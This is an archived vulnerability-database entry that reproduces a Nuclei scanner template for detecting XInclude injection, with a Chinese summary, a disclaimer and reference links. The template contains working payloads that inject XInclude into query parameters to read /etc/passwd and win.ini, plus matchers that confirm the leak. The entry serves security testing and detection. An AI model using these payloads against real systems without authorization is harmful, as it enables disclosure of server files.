---
title: 'xinclude-injection: XInclude Injection - Detection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: XInclude Injection
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/injection/xinclude-injection.yaml
biupoc_url: https://poc.biu.life/ti/yfs5ltm1K8cKAMj5vJwcvau3C7RcTc8Ap-ETN_pFDq3bg1o90_fwufDRU6U9GtTiy4JxS5zsiaE9UF0
references:
- https://portswigger.net/web-security/xxe/lab-xinclude-attack
- https://portswigger.net/web-security/xxe
- https://mrnumberx.medium.com/xinclude-to-retrieve-files-lab-writeup-3245c2130d7c
- https://www.reddit.com/r/Hacking_Tutorials/comments/t81lwb/i_was_learning_about_xxe_injection_from/
- https://hackviser.com/tactics/pentesting/web/xxe
- https://github.com/sobinge/PayloadsAllThesobinge/blob/master/XXE%20Injection/README.md
- https://intrusionz3r0.gitbook.io/intrusionz3r0/hacking-web/vulnerabilities/xml-external-entity-xxe-injection
- https://brightsec.com/blog/xxe-attack/
- https://www.youtube.com/watch?v=uY9nFxsbbOs
- https://vishal-chandak.medium.com/solving-portswigger-academy-exploiting-xinclude-to-retrieve-files-ca77a86e9916
- https://www.yeswehack.com/learn-bug-bounty/xml-external-entity-guide-xxe
- https://hackmd.io/@SBK6401/r1HITj4mh/https%3A%2F%2Fhackmd.io%2F%40SBK6401%2FH16Uf_D73
- https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html
- https://github.com/projectdiscovery/nuclei-templates/issues/14775
- https://cvefeed.io/vuln/detail/CVE-2026-33913
---

# xinclude-injection: XInclude Injection - Detection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/yfs5ltm1K8cKAMj5vJwcvau3C7RcTc8Ap-ETN_pFDq3bg1o90_fwufDRU6U9GtTiy4JxS5zsiaE9UF0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：XInclude Injection
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

XInclude is a part of the XML specification that allows an XML document to be built from sub-documents. You can place an XInclude attack within any data value in an XML document, so the attack can be performed in situations where you only control a single item of data that is placed into a server-side XML document.

## PoC

```yaml
id: xinclude-injection

info:
  name: XInclude Injection - Detection
  author: DhiyaneshDK,ritikchaddha
  severity: high
  description: |
    XInclude is a part of the XML specification that allows an XML document to be built from sub-documents. You can place an XInclude attack within any data value in an XML document, so the attack can be performed in situations where you only control a single item of data that is placed into a server-side XML document.
  reference:
    - https://d0pt3x.gitbook.io/passion/webapp-security/xxe-attacks/xinclude-attacks
  tags: dast,xxe,xinclude,vuln

http:
  - pre-condition:
      - type: dsl
        dsl:
          - 'method == "GET"'

    payloads:
      xinc_fuzz:
        - '<asd xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></asd>'
        - '<asd xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///c:/windows/win.ini"/></asd>'

    fuzzing:
      - part: query
        type: replace # replaces existing parameter value with fuzz payload
        mode: multiple # replaces all parameters value with fuzz payload
        fuzz:
          - '{{xinc_fuzz}}'

    stop-at-first-match: true
    matchers-condition: or
    matchers:
      - type: regex
        name: linux
        part: body
        regex:
          - 'root:.*?:[0-9]*:[0-9]*:'

      - type: word
        name: windows
        part: body
        words:
          - 'for 16-bit app support'
# digest: 4a0a00473045022100e69db58569b4f4e5f60abf7e90300e73b9999127ef3b07cc6e90798e22187bdd0220062843c2ed9f731d9b4985e0b587e5f3e8ac58c29aa83a84f18d21ca4dcda0e4:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_xinclude-injection-xinclude-injection-detection.yaml`](../../pocs/2025/2025_xinclude-injection-xinclude-injection-detection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/injection/xinclude-injection.yaml
- https://portswigger.net/web-security/xxe/lab-xinclude-attack
- https://portswigger.net/web-security/xxe
- https://mrnumberx.medium.com/xinclude-to-retrieve-files-lab-writeup-3245c2130d7c
- https://www.reddit.com/r/Hacking_Tutorials/comments/t81lwb/i_was_learning_about_xxe_injection_from/
- https://hackviser.com/tactics/pentesting/web/xxe
- https://github.com/sobinge/PayloadsAllThesobinge/blob/master/XXE%20Injection/README.md
- https://intrusionz3r0.gitbook.io/intrusionz3r0/hacking-web/vulnerabilities/xml-external-entity-xxe-injection
- https://brightsec.com/blog/xxe-attack/
- https://www.youtube.com/watch?v=uY9nFxsbbOs
- https://vishal-chandak.medium.com/solving-portswigger-academy-exploiting-xinclude-to-retrieve-files-ca77a86e9916
- https://www.yeswehack.com/learn-bug-bounty/xml-external-entity-guide-xxe
- https://hackmd.io/@SBK6401/r1HITj4mh/https%3A%2F%2Fhackmd.io%2F%40SBK6401%2FH16Uf_D73
- https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html
- https://github.com/projectdiscovery/nuclei-templates/issues/14775
- https://cvefeed.io/vuln/detail/CVE-2026-33913
